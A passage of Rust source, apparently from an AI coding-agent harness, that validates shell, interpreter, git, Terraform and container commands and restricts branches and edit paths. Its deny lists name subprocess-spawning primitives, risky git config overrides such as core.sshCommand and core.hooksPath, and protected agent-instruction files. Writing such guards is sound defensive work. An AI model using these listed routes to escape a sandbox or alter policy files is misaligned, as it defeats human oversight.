    }
    Err(AgentError::ForbiddenWriteBoundary(
        "unterminated `$'...'` quote in shell command".to_string(),
    ))
}

fn extract_balanced_parens(script: &str, start: usize) -> Result<(String, usize), AgentError> {
    let bytes = script.as_bytes();
    let mut idx = start;
    let mut depth = 1usize;
    let mut in_single = false;
    let mut in_double = false;

    while idx < bytes.len() {
        let b = bytes[idx];
        if in_single {
            if b == b'\'' {
                in_single = false;
            }
            idx += 1;
            continue;
        }
        if in_double {
            if b == b'\\' {
                if idx + 1 >= bytes.len() {
                    return Err(AgentError::ForbiddenWriteBoundary(
                        "unterminated escape inside `$(...)`".to_string(),
                    ));
                }
                idx += 2;
                continue;
            }
            if b == b'$' && bytes.get(idx + 1) == Some(&b'(') {
                let (_nested, after) = extract_balanced_parens(script, idx + 2)?;
                idx = after;
                continue;
            }
            if b == b'"' {
                in_double = false;
            }
            idx += 1;
            continue;
        }

        if b == b'\\' {
            if idx + 1 >= bytes.len() {
                return Err(AgentError::ForbiddenWriteBoundary(
                    "unterminated escape inside `(...)`".to_string(),
                ));
            }
            idx += 2;
            continue;
        }
        if b == b'\'' {
            in_single = true;
            idx += 1;
            continue;
        }
        if b == b'"' {
            in_double = true;
            idx += 1;
            continue;
        }
        if b == b'`' {
            let (_bt, after_bt) = extract_backtick_script(script, idx + 1, false)?;
            idx = after_bt;
            continue;
        }
        if b == b'#' && (idx == start || matches!(bytes[idx - 1], b' ' | b'\t' | b'\n' | b'\r' | b';' | b'(')) {
            while idx < bytes.len() && bytes[idx] != b'\n' && bytes[idx] != b'\r' {
                idx += 1;
            }
            continue;
        }
        if b == b'(' {
            depth += 1;
            idx += 1;
            continue;
        }
        if b == b')' {
            depth -= 1;
            if depth == 0 {
                return Ok((script[start..idx].to_string(), idx + 1));
            }
            idx += 1;
            continue;
        }
        idx += 1;
    }

    Err(AgentError::ForbiddenWriteBoundary(
        "unterminated `(` / `$(...)` subshell in shell command".to_string(),
    ))
}

fn extract_pure_arithmetic_inner(inner: &str) -> Option<&str> {
    if !inner.starts_with('(') || !inner.ends_with(')') {
        return None;
    }
    let Ok((sub, after_close)) = extract_balanced_parens(inner, 1) else {
        return None;
    };
    if after_close == inner.len() {
        let _ = sub;
        Some(&inner[1..inner.len() - 1])
    } else {
        // `$((cmd1); cmd2)` closes the inner `(` before the end — it is a subshell inside `$(...)`, NOT arithmetic!
        None
    }
}

fn extract_balanced_braces(script: &str, start: usize) -> Result<(String, usize), AgentError> {
    let bytes = script.as_bytes();
    let mut idx = start;
    let mut depth = 1usize;
    let mut in_single = false;
    let mut in_double = false;

    while idx < bytes.len() {
        let b = bytes[idx];
        if in_single {
            if b == b'\'' {
                in_single = false;
            }
            idx += 1;
            continue;
        }
        if in_double {
            if b == b'\\' {
                if idx + 1 >= bytes.len() {
                    return Err(AgentError::ForbiddenWriteBoundary(
                        "unterminated escape inside `${...}`".to_string(),
                    ));
                }
                idx += 2;
                continue;
            }
            if b == b'$' && bytes.get(idx + 1) == Some(&b'(') {
                let (_nested, after) = extract_balanced_parens(script, idx + 2)?;
                idx = after;
                continue;
            }
            if b == b'"' {
                in_double = false;
            }
            idx += 1;
            continue;
        }
        if b == b'\\' {
            if idx + 1 >= bytes.len() {
                return Err(AgentError::ForbiddenWriteBoundary(
                    "unterminated escape inside `${...}`".to_string(),
                ));
            }
            idx += 2;
            continue;
        }
        if b == b'\'' {
            in_single = true;
            idx += 1;
            continue;
        }
        if b == b'"' {
            in_double = true;
            idx += 1;
            continue;
        }
        if b == b'{' {
            depth += 1;
            idx += 1;
            continue;
        }
        if b == b'}' {
            depth -= 1;
            if depth == 0 {
                return Ok((script[start..idx].to_string(), idx + 1));
            }
            idx += 1;
            continue;
        }
        idx += 1;
    }

    Err(AgentError::ForbiddenWriteBoundary(
        "unterminated `${...}` parameter expansion in shell command".to_string(),
    ))
}

fn extract_backtick_script(
    script: &str,
    mut idx: usize,
    in_double_quotes: bool,
) -> Result<(String, usize), AgentError> {
    let bytes = script.as_bytes();
    let mut inner = String::new();

    while idx < bytes.len() {
        let b = bytes[idx];
        if b == b'`' {
            return Ok((inner, idx + 1));
        }
        if b == b'\\' {
            if idx + 1 >= bytes.len() {
                return Err(AgentError::ForbiddenWriteBoundary(
                    "unterminated escape inside backtick command substitution".to_string(),
                ));
            }
            let next = bytes[idx + 1];
            if next == b'\n' {
                idx += 2;
                continue;
            }
            if matches!(next, b'`' | b'\\' | b'$') || (in_double_quotes && next == b'"') {
                inner.push(next as char);
                idx += 2;
                continue;
            }
            let ch = script[idx + 1..].chars().next().unwrap_or('\0');
            inner.push('\\');
            inner.push(ch);
            idx += 1 + ch.len_utf8();
            continue;
        }
        let ch = script[idx..].chars().next().unwrap_or('\0');
        inner.push(ch);
        idx += ch.len_utf8();
    }

    Err(AgentError::ForbiddenWriteBoundary(
        "unterminated backtick command substitution in shell command".to_string(),
    ))
}

fn extract_nested_substitutions_only(
    expr: &str,
    nested_scripts: &mut Vec<String>,
) -> Result<(), AgentError> {
    let bytes = expr.as_bytes();
    let mut idx = 0usize;
    let mut in_single = false;
    let mut in_double = false;

    while idx < bytes.len() {
        let b = bytes[idx];
        if in_single {
            if b == b'\'' {
                in_single = false;
            }
            idx += 1;
            continue;
        }
        if b == b'\\' {
            idx = (idx + 2).min(bytes.len());
            continue;
        }
        if b == b'\'' && !in_double {
            in_single = true;
            idx += 1;
            continue;
        }
        if b == b'"' {
            in_double = !in_double;
            idx += 1;
            continue;
        }
        if b == b'`' {
            let (bt, after_bt) = extract_backtick_script(expr, idx + 1, in_double)?;
            nested_scripts.push(bt);
            idx = after_bt;
            continue;
        }
        if b == b'$' && bytes.get(idx + 1) == Some(&b'(') {
            let (inner, after_close) = extract_balanced_parens(expr, idx + 2)?;
            if let Some(arith_inner) = extract_pure_arithmetic_inner(&inner) {
                extract_nested_substitutions_only(arith_inner, nested_scripts)?;
            } else {
                nested_scripts.push(inner);
            }
            idx = after_close;
            continue;
        }
        idx += 1;
    }
    Ok(())
}

// ---------------------------------------------------------------------------
// Scripting Interpreters, Git, IaC, Container, and Path Helpers
// ---------------------------------------------------------------------------

fn is_python_binary(prog: &str) -> bool {
    prog == "python"
        || prog == "pypy"
        || prog == "pypy3"
        || prog.starts_with("python2")
        || prog.starts_with("python3")
}

fn validate_python_invocation(prog: &str, args: &[String]) -> Result<(), AgentError> {
    if args.is_empty() {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "`{prog}` invoked without script or `-m` module (interactive stdin) is forbidden"
        )));
    }

    let mut idx = 0usize;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if tok == "-" {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "`{prog} -` reading code from stdin is forbidden"
            )));
        }
        if tok == "-c" {
            let Some(code) = args.get(idx + 1) else {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`{prog} -c` missing inline code argument"
                )));
            };
            validate_inline_interpreter_code(prog, code)?;
            for extra in &args[idx + 2..] {
                if references_protected_repo_target(extra) {
                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                        "`{prog} -c` argument `{extra}` targeting `.git` / policy path is forbidden"
                    )));
                }
            }
            return Ok(());
        }
        if tok == "-m" {
            let Some(module) = args.get(idx + 1) else {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`{prog} -m` missing module name"
                )));
            };
            let mod_lower = module.trim().to_ascii_lowercase();
            if matches!(
                mod_lower.as_str(),
                "pip"
                    | "ensurepip"
                    | "http.server"
                    | "webbrowser"
                    | "code"
                    | "pdb"
                    | "timeit"
                    | "smtpd"
                    | "ftplib"
                    | "telnetlib"
            ) {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`{prog} -m {module}` is forbidden inside the Makefast agent harness"
                )));
            }
            for extra in &args[idx + 2..] {
                if references_protected_repo_target(extra) {
                    return Err(AgentError::ForbiddenWriteBoundary(format!(
                        "`{prog} -m {module}` argument `{extra}` targeting `.git` / policy path is forbidden"
                    )));
                }
            }
            return Ok(());
        }
        if matches!(tok, "-W" | "-X" | "--check-hash-based-pycs") {
            if idx + 1 >= args.len() {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`{prog} {tok}` missing argument"
                )));
            }
            idx += 2;
            continue;
        }
        if tok.starts_with('-') && !tok.starts_with("--") && tok.len() > 1 {
            let chars: Vec<char> = tok[1..].chars().collect();
            let mut c_idx = 0usize;
            while c_idx < chars.len() {
                match chars[c_idx] {
                    'c' => {
                        let rest: String = chars[c_idx + 1..].iter().collect();
                        let code = if rest.is_empty() {
                            args.get(idx + 1).ok_or_else(|| {
                                AgentError::ForbiddenWriteBoundary(format!(
                                    "`{prog} {tok}` missing inline code argument"
                                ))
                            })?
                        } else {
                            &rest
                        };
                        return validate_inline_interpreter_code(prog, code);
                    }
                    'm' => {
                        let rest: String = chars[c_idx + 1..].iter().collect();
                        let module = if rest.is_empty() {
                            args.get(idx + 1).ok_or_else(|| {
                                AgentError::ForbiddenWriteBoundary(format!(
                                    "`{prog} {tok}` missing module name"
                                ))
                            })?
                        } else {
                            &rest
                        };
                        if matches!(
                            module.trim().to_ascii_lowercase().as_str(),
                            "pip" | "ensurepip" | "http.server" | "code" | "pdb" | "timeit"
                        ) {
                            return Err(AgentError::ForbiddenWriteBoundary(format!(
                                "`{prog} -m {module}` is forbidden"
                            )));
                        }
                        return Ok(());
                    }
                    'W' | 'X' => break,
                    'b' | 'B' | 'd' | 'E' | 'i' | 'I' | 'O' | 'P' | 'q' | 's' | 'S' | 'u' | 'v'
                    | 'V' | 'h' => {
                        c_idx += 1;
                    }
                    other => {
                        return Err(AgentError::ForbiddenWriteBoundary(format!(
                            "unsupported `{prog} -{other}` flag rejected by command guard"
                        )));
                    }
                }
            }
            idx += 1;
            continue;
        }
        if matches!(tok, "--version" | "--help") {
            return Ok(());
        }
        if tok.starts_with('-') {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported `{prog} {tok}` flag rejected by command guard"
            )));
        }
        break;
    }

    if idx >= args.len() {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "`{prog}` missing script path"
        )));
    }
    for arg in &args[idx..] {
        if arg.trim() == "-" || references_protected_repo_target(arg) {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "`{prog}` argument `{arg}` is forbidden"
            )));
        }
    }
    Ok(())
}

fn validate_js_runtime_invocation(prog: &str, args: &[String]) -> Result<(), AgentError> {
    if args.is_empty() {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "`{prog}` REPL invocation without script is forbidden"
        )));
    }

    let mut idx = 0usize;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if tok == "-" {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "`{prog} -` reading code from stdin is forbidden"
            )));
        }
        if matches!(tok, "-e" | "--eval" | "-p" | "--print" | "eval") {
            let Some(code) = args.get(idx + 1) else {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`{prog} {tok}` missing inline code argument"
                )));
            };
            validate_inline_interpreter_code(prog, code)?;
            idx += 2;
            continue;
        }
        if let Some(code) = tok
            .strip_prefix("--eval=")
            .or_else(|| tok.strip_prefix("--print="))
            .or_else(|| {
                if !tok.starts_with("--") {
                    tok.strip_prefix("-e").or_else(|| tok.strip_prefix("-p"))
                } else {
                    None
                }
            })
        {
            if !code.is_empty() || tok.contains('=') {
                validate_inline_interpreter_code(prog, code)?;
                idx += 1;
                continue;
            }
        }
        if references_protected_repo_target(tok) {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "`{prog}` argument `{tok}` targeting `.git` / policy path is forbidden"
            )));
        }
        idx += 1;
    }
    Ok(())
}

fn validate_scripting_invocation(prog: &str, args: &[String]) -> Result<(), AgentError> {
    if args.is_empty() {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "`{prog}` invoked without script (stdin) is forbidden"
        )));
    }

    let mut idx = 0usize;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if tok == "-" {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "`{prog} -` reading code from stdin is forbidden"
            )));
        }
        if matches!(tok, "-e" | "-E" | "-r" | "--eval" | "--run") {
            let Some(code) = args.get(idx + 1) else {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`{prog} {tok}` missing inline code"
                )));
            };
            validate_inline_interpreter_code(prog, code)?;
            idx += 2;
            continue;
        }
        if tok.starts_with('-') && !tok.starts_with("--") && tok.len() > 1 {
            let flags = &tok[1..];
            if let Some(pos) = flags.find(['e', 'E', 'r']) {
                let tail = &flags[pos + 1..];
                if tail.is_empty() {
                    let Some(code) = args.get(idx + 1) else {
                        return Err(AgentError::ForbiddenWriteBoundary(format!(
                            "`{prog} {tok}` missing inline code"
                        )));
                    };
                    validate_inline_interpreter_code(prog, code)?;
                    idx += 2;
                    continue;
                } else {
                    validate_inline_interpreter_code(prog, tail)?;
                    idx += 1;
                    continue;
                }
            }
        }
        if references_protected_repo_target(tok) {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "`{prog}` argument `{tok}` targeting `.git` / policy path is forbidden"
            )));
        }
        idx += 1;
    }
    Ok(())
}

fn validate_inline_interpreter_code(prog: &str, code: &str) -> Result<(), AgentError> {
    let lower = code.to_ascii_lowercase();

    if lower.contains(".git")
        || lower.contains(".makefast")
        || lower.contains("makefast.toml")
        || lower.contains(".github/workflows")
        || lower.contains(".claude")
        || lower.contains(".cursor")
    {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "`{prog}` inline code referencing `.git` or protected policy files is forbidden"
        )));
    }

    for sub_prim in [
        "os.system",
        "os.popen",
        "os.exec",
        "os.spawn",
        "os.posix_spawn",
        "pty.spawn",
        "subprocess",
        "child_process",
        "deno.command",
        "bun.spawn",
        "kernel.system",
        "shell_exec",
        "proc_open",
        "passthru",
    ] {
        if lower.contains(sub_prim) {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "`{prog}` inline code spawning subprocesses via `{sub_prim}` is forbidden"
            )));
        }
    }

    let words: Vec<&str> = lower
        .split(|c: char| !c.is_ascii_alphanumeric() && c != '-' && c != '_')
        .filter(|w| !w.is_empty())
        .collect();

    for word in &words {
        if FORBIDDEN_INFRA_BINARIES.contains(word)
            || PRIVILEGE_ESCALATORS.contains(word)
            || matches!(*word, "tofu" | "terraform" | "terragrunt")
        {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "`{prog}` inline code referencing forbidden tool `{word}` is blocked"
            )));
        }
    }

    if words.contains(&"git") {
        for word in &words {
            if FORBIDDEN_GIT_SUBCOMMANDS.contains(word) {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`{prog}` inline code invoking `git {word}` is forbidden"
                )));
            }
        }
    }

    Ok(())
}

fn validate_git_invocation(args: &[String]) -> Result<(), AgentError> {
    let mut idx = 0usize;
    let mut saw_help_or_version = false;

    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if tok == "--exec-path" || tok.starts_with("--exec-path=") {
            return Err(AgentError::ForbiddenWriteBoundary(
                "`git --exec-path` is hard-blocked inside the Makefast agent harness".to_string(),
            ));
        }
        if tok == "-c" {
            let Some(kv) = args.get(idx + 1) else {
                return Err(AgentError::ForbiddenWriteBoundary(
                    "`git -c` is missing `<key>=<value>` argument".to_string(),
                ));
            };
            validate_git_config_override(kv)?;
            idx += 2;
            continue;
        }
        if let Some(kv) = tok.strip_prefix("-c") {
            if !kv.is_empty() && !tok.starts_with("--") {
                validate_git_config_override(kv)?;
                idx += 1;
                continue;
            }
        }
        if tok == "--config-env" {
            let Some(kv) = args.get(idx + 1) else {
                return Err(AgentError::ForbiddenWriteBoundary(
                    "`git --config-env` is missing `<key>=<envvar>` argument".to_string(),
                ));
            };
            validate_git_config_override(kv)?;
            idx += 2;
            continue;
        }
        if let Some(kv) = tok.strip_prefix("--config-env=") {
            validate_git_config_override(kv)?;
            idx += 1;
            continue;
        }
        if matches!(
            tok,
            "-C" | "--git-dir" | "--work-tree" | "--namespace" | "--super-prefix"
        ) {
            if idx + 1 >= args.len() {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`git {tok}` is missing required argument"
                )));
            }
            idx += 2;
            continue;
        }
        if (tok.starts_with("-C") && !tok.starts_with("--") && tok.len() > 2)
            || tok.starts_with("--git-dir=")
            || tok.starts_with("--work-tree=")
            || tok.starts_with("--namespace=")
            || tok.starts_with("--super-prefix=")
            || tok.starts_with("--list-cmds=")
        {
            idx += 1;
            continue;
        }
        if matches!(
            tok,
            "-p" | "--paginate"
                | "-P"
                | "--no-pager"
                | "--no-replace-objects"
                | "--bare"
                | "--literal-pathspecs"
                | "--glob-pathspecs"
                | "--noglob-pathspecs"
                | "--icase-pathspecs"
                | "--no-optional-locks"
                | "--no-lazy-fetch"
                | "--no-advice"
        ) {
            idx += 1;
            continue;
        }
        if matches!(tok, "-v" | "--version" | "-h" | "--help") {
            saw_help_or_version = true;
            idx += 1;
            continue;
        }
        if tok.starts_with('-') {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported global `git {tok}` flag rejected by fail-closed command guard"
            )));
        }
        break;
    }

    let Some(sub_raw) = args.get(idx) else {
        if saw_help_or_version {
            return Ok(());
        }
        return Err(AgentError::ForbiddenWriteBoundary(
            "`git` invocation without an explicit read-only subcommand is forbidden".to_string(),
        ));
    };

    let sub = sub_raw.trim().to_ascii_lowercase();
    if FORBIDDEN_GIT_SUBCOMMANDS.contains(&sub.as_str()) {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "direct git mutation/transport `git {sub}` is hard-blocked; agents must output via ProposePullRequest"
        )));
    }

    // Also block `--output=<.git/...>` on read-only git subcommands such as `git diff --output=.git/hooks/...`.
    for arg in &args[idx + 1..] {
        if let Some(out_path) = arg.strip_prefix("--output=") {
            if references_protected_repo_target(out_path) {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`git {sub} --output` targeting protected path `{out_path}` is forbidden"
                )));
            }
        }
    }

    Ok(())
}

fn validate_git_config_override(kv: &str) -> Result<(), AgentError> {
    let key = kv
        .split_once('=')
        .map(|(k, _)| k)
        .unwrap_or(kv)
        .trim()
        .to_ascii_lowercase();

    if key.is_empty()
        || key.starts_with("alias.")
        || key.starts_with("remote.")
        || key.starts_with("url.")
        || key.starts_with("filter.")
        || key.starts_with("credential.")
        || key.starts_with("protocol.ext")
        || matches!(
            key.as_str(),
            "core.sshcommand"
                | "core.hookspath"
                | "core.fsmonitor"
                | "core.gitproxy"
                | "core.askpass"
                | "core.editor"
                | "core.pager"
                | "diff.external"
                | "protocol.allow"
                | "gpg.program"
                | "gpg.ssh.program"
        )
    {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "unsafe git config override `{key}` is hard-blocked inside the Makefast agent harness"
        )));
    }
    Ok(())
}

fn validate_iac_invocation(prog: &str, args: &[String]) -> Result<(), AgentError> {
    let mut idx = 0usize;
    let mut saw_version_or_help = false;

    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if tok == "-chdir" || tok == "--chdir" || tok == "--terragrunt-working-dir" {
            if idx + 1 >= args.len() {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`{prog} {tok}` missing directory argument"
                )));
            }
            idx += 2;
            continue;
        }
        if tok.starts_with("-chdir=")
            || tok.starts_with("--chdir=")
            || matches!(tok, "-no-color" | "--no-color")
            || tok.starts_with("--terragrunt-")
        {
            idx += 1;
            continue;
        }
        if matches!(
            tok,
            "-v" | "-version" | "--version" | "-h" | "-help" | "--help"
        ) {
            saw_version_or_help = true;
            idx += 1;
            continue;
        }
        if tok.starts_with('-') {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported global `{prog} {tok}` flag rejected by fail-closed command guard"
            )));
        }
        break;
    }

    let Some(sub_raw) = args.get(idx) else {
        if saw_version_or_help {
            return Ok(());
        }
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "IaC state mutation `{prog}` is hard-blocked; agents may only propose HCL changes in a PR"
        )));
    };

    let sub = sub_raw.trim().to_ascii_lowercase();
    if matches!(
        sub.as_str(),
        "apply"
            | "destroy"
            | "import"
            | "state"
            | "force-unlock"
            | "taint"
            | "untaint"
            | "workspace"
            | "login"
            | "logout"
            | "push"
            | "console"
            | "run-all"
    ) {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "IaC state mutation `{prog} {sub}` is hard-blocked; agents may only propose HCL changes in a PR"
        )));
    }
    Ok(())
}

fn validate_container_cli_invocation(prog: &str, args: &[String]) -> Result<(), AgentError> {
    let mut idx = 0usize;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if matches!(
            tok,
            "-H" | "--host" | "--context" | "-c" | "--config" | "-l" | "--log-level"
        ) {
            if idx + 1 >= args.len() {
                return Err(AgentError::ForbiddenWriteBoundary(format!(
                    "`{prog} {tok}` missing argument"
                )));
            }
            idx += 2;
            continue;
        }
        if tok.starts_with("--host=")
            || tok.starts_with("--context=")
            || tok.starts_with("--config=")
            || tok.starts_with("--log-level=")
            || tok.starts_with("--tls")
            || matches!(tok, "-D" | "--debug" | "-v" | "--version")
        {
            idx += 1;
            continue;
        }
        if tok.starts_with('-') {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "unsupported global `{prog} {tok}` flag rejected by fail-closed command guard"
            )));
        }
        break;
    }

    let sub1 = args
        .get(idx)
        .map(|s| s.trim().to_ascii_lowercase())
        .unwrap_or_default();
    let sub2 = args
        .get(idx + 1)
        .map(|s| s.trim().to_ascii_lowercase())
        .unwrap_or_default();

    for sub in [&sub1, &sub2] {
        if matches!(sub.as_str(), "push" | "login" | "run" | "exec" | "copy") {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "container/registry operation `{prog} {sub}` is hard-blocked inside the Makefast agent harness"
            )));
        }
    }
    Ok(())
}

fn split_env_assignment(tok: &str) -> Option<(&str, &str)> {
    let (name, val) = tok.split_once('=')?;
    if name.is_empty() {
        return None;
    }
    let valid_ident = name.bytes().enumerate().all(|(i, b)| {
        if i == 0 {
            b.is_ascii_alphabetic() || b == b'_'
        } else {
            b.is_ascii_alphanumeric() || b == b'_'
        }
    });
    if valid_ident {
        Some((name, val))
    } else {
        None
    }
}

fn validate_env_assignment_safety(name: &str, val: &str) -> Result<(), AgentError> {
    let upper = name.to_ascii_uppercase();
    if FORBIDDEN_EXEC_ENV_KEYS.contains(&upper.as_str()) || upper.starts_with("GIT_CONFIG_KEY_") {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "setting execution-hijacking environment variable `{name}` is forbidden"
        )));
    }
    if references_protected_repo_target(val) {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "environment variable `{name}` referencing protected `.git` / policy path is forbidden"
        )));
    }
    Ok(())
}

fn references_protected_repo_target(raw: &str) -> bool {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return false;
    }
    if check_single_path_for_protected_target(trimmed) {
        return true;
    }
    if let Some((_lhs, rhs)) = trimmed.split_once('=') {
        if check_single_path_for_protected_target(rhs.trim()) {
            return true;
        }
    }
    false
}

fn check_single_path_for_protected_target(candidate: &str) -> bool {
    let mut normalized_parts: Vec<&str> = Vec::new();
    for seg in candidate.split(['/', '\\']) {
        if seg.is_empty() || seg == "." {
            continue;
        }
        let lower = seg.to_ascii_lowercase();
        if matches!(lower.as_str(), ".git" | ".makefast") {
            return true;
        }
        if lower.starts_with('.')
            && lower != ".."
            && lower.chars().any(|c| matches!(c, '*' | '?' | '['))
        {
            return true;
        }
        normalized_parts.push(seg);
    }

    if !normalized_parts.is_empty() {
        let joined = normalized_parts.join("/");
        if is_instruction_or_policy_path(&joined) {
            return true;
        }
    }
    false
}

// ---------------------------------------------------------------------------
// Branch & Edit Path Guards (`AgentToolGuard`)
// ---------------------------------------------------------------------------

fn validate_agent_write_branch(raw_branch: &str, default_branch: &str) -> Result<(), AgentError> {
    let branch = strip_refs_heads(raw_branch.trim());
    let default_clean = strip_refs_heads(default_branch.trim());

    if branch.is_empty() {
        return Err(AgentError::ForbiddenWriteBoundary(
            "target branch must not be empty".to_string(),
        ));
    }

    if (!default_clean.is_empty() && branch.eq_ignore_ascii_case(default_clean))
        || matches!(
            branch.to_ascii_lowercase().as_str(),
            "main" | "master" | "trunk" | "production" | "prod"
        )
    {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "direct write or push to protected/default branch `{branch}` is forbidden"
        )));
    }

    if branch.contains("..")
        || branch.contains("//")
        || branch.contains("@{")
        || branch.contains('\0')
        || branch.chars().any(|c| {
            c.is_ascii_whitespace()
                || c.is_ascii_control()
                || matches!(c, ':' | '~' | '^' | '?' | '*' | '[' | '\\')
        })
        || branch.ends_with('/')
        || branch.ends_with(".lock")
    {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "invalid target branch `{branch}`"
        )));
    }

    let Some(rest) = ALLOWED_AGENT_BRANCH_PREFIXES
        .iter()
        .find_map(|prefix| branch.strip_prefix(prefix))
    else {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "branch `{branch}` is forbidden; agent commits are restricted to makefast/*, fix/*, or feat/*"
        )));
    };

    if rest.is_empty() || rest.starts_with('/') {
        return Err(AgentError::ForbiddenWriteBoundary(format!(
            "branch `{branch}` must have a non-empty branch slug"
        )));
    }

    Ok(())
}

fn strip_refs_heads(branch: &str) -> &str {
    branch.strip_prefix("refs/heads/").unwrap_or(branch)
}

/// Stateful PR-only agent capability guard enforcing branch, path, symlink, and command
/// write boundaries rooted at a repository's `default_branch` (`product-plan.md §1, §3.3`).
#[derive(Debug, Clone)]
pub struct AgentToolGuard {
    default_branch: String,
}

impl AgentToolGuard {
    /// Creates a new [`AgentToolGuard`] protecting `default_branch` (as well as `main`/`master`).
    pub fn new(default_branch: impl Into<String>) -> Self {
        let raw = default_branch.into();
        let cleaned = strip_refs_heads(raw.trim());
        Self {
            default_branch: if cleaned.is_empty() {
                "main".to_string()
            } else {
                cleaned.to_string()
            },
        }
    }

    /// Configured protected default branch name.
    pub fn default_branch(&self) -> &str {
        &self.default_branch
    }

    /// Authorizes an agent tool invocation under this guard's protected `default_branch`.
    pub fn authorize_tool(
        &self,
        tool_name: &str,
        target_branch: Option<&str>,
    ) -> Result<AgentToolKind, AgentError> {
        authorize_tool_call(tool_name, target_branch, &self.default_branch)
    }

    /// Normalizes and validates an agent-proposed branch or slug into a safe non-default
    /// branch (`makefast/<slug>`, `fix/<slug>`, or `feat/<slug>`), rejecting protected
    /// branch names (`main`, `master`, `default_branch`), refspec colons (`:`), `..`
    /// traversal, and malformed Git refs.
    pub fn validate_proposed_branch(&self, branch_or_slug: &str) -> Result<String, AgentError> {
        let trimmed = branch_or_slug.trim();
        if trimmed.is_empty() {
            return Err(AgentError::ForbiddenWriteBoundary(
                "proposed branch slug must not be empty".to_string(),
            ));
        }

        let stripped = strip_refs_heads(trimmed);
        if stripped.eq_ignore_ascii_case(&self.default_branch)
            || matches!(
                stripped.to_ascii_lowercase().as_str(),
                "main" | "master" | "trunk" | "production" | "prod" | "head"
            )
        {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "direct write or push to protected/default branch `{stripped}` is forbidden"
            )));
        }

        let candidate = if ALLOWED_AGENT_BRANCH_PREFIXES
            .iter()
            .any(|prefix| stripped.starts_with(prefix))
        {
            stripped.to_string()
        } else if stripped.contains('/') || trimmed.starts_with("refs/") {
            // Do not mask arbitrary non-allowlisted namespaces such as `refs/heads/main`,
            // `origin/main`, or `release/1.0` behind `makefast/`.
            stripped.to_string()
        } else {
            format!("makefast/{stripped}")
        };

        // Also reject `makefast/main`, `fix/main`, etc. if the leaf mimics a refspec or traversal.
        validate_agent_write_branch(&candidate, &self.default_branch)?;
        self.authorize_tool("commit_fork_branch", Some(&candidate))?;
        self.authorize_tool("propose_pull_request", Some(&candidate))?;
        Ok(candidate)
    }

    /// Validates that `relative_path` is a safe repository-relative file path inside
    /// `worktree_root`, blocking:
    /// - empty, absolute, NUL-containing, backslash-containing, or `..` traversal paths,
    /// - `.git/*` and `.makefast/*` internal directories,
    /// - `.claude/*`, `.cursor/*`, `.github/workflows/*`, `makefast.toml`, `AGENTS.md`,
    ///   `CLAUDE.md`, `GEMINI.md`, `.cursorrules`, and `copilot-instructions.md` tampering,
    /// - symlinked ancestor directories or symlinked/directory target entries inside `worktree_root`.
    pub fn validate_edit_path(
        &self,
        worktree_root: &Path,
        relative_path: &str,
    ) -> Result<PathBuf, AgentError> {
        let trimmed = relative_path.trim();
        if trimmed.is_empty() {
            return Err(AgentError::ForbiddenWriteBoundary(
                "proposed edit path must not be empty".to_string(),
            ));
        }
        if trimmed.contains('\0') || trimmed.contains('\\') {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "proposed edit path `{relative_path}` contains forbidden path characters"
            )));
        }

        let rel = Path::new(trimmed);
        if rel.is_absolute() {
            return Err(AgentError::ForbiddenWriteBoundary(format!(
                "proposed edit path `{relative_path}` must be relative to the fork worktree"
            )));
        }

        let mut clean_parts: Vec<String> = Vec::new();
        for comp in rel.components() {
            match comp {
                Component::Normal(os) => {
                    let seg = os.to_str().ok_or_else(|| {
                        AgentError::ForbiddenWriteBoundary(format!(
                            "proposed edit path `{relative_path}` is not valid UTF-8"
                        ))
                    })?;
                    if seg.is_empty() || seg == "." || seg == ".." {
                        return Err(AgentError::ForbiddenWriteBoundary(format!(
                            "invalid path segment `{seg}` in `{relative_path}`"
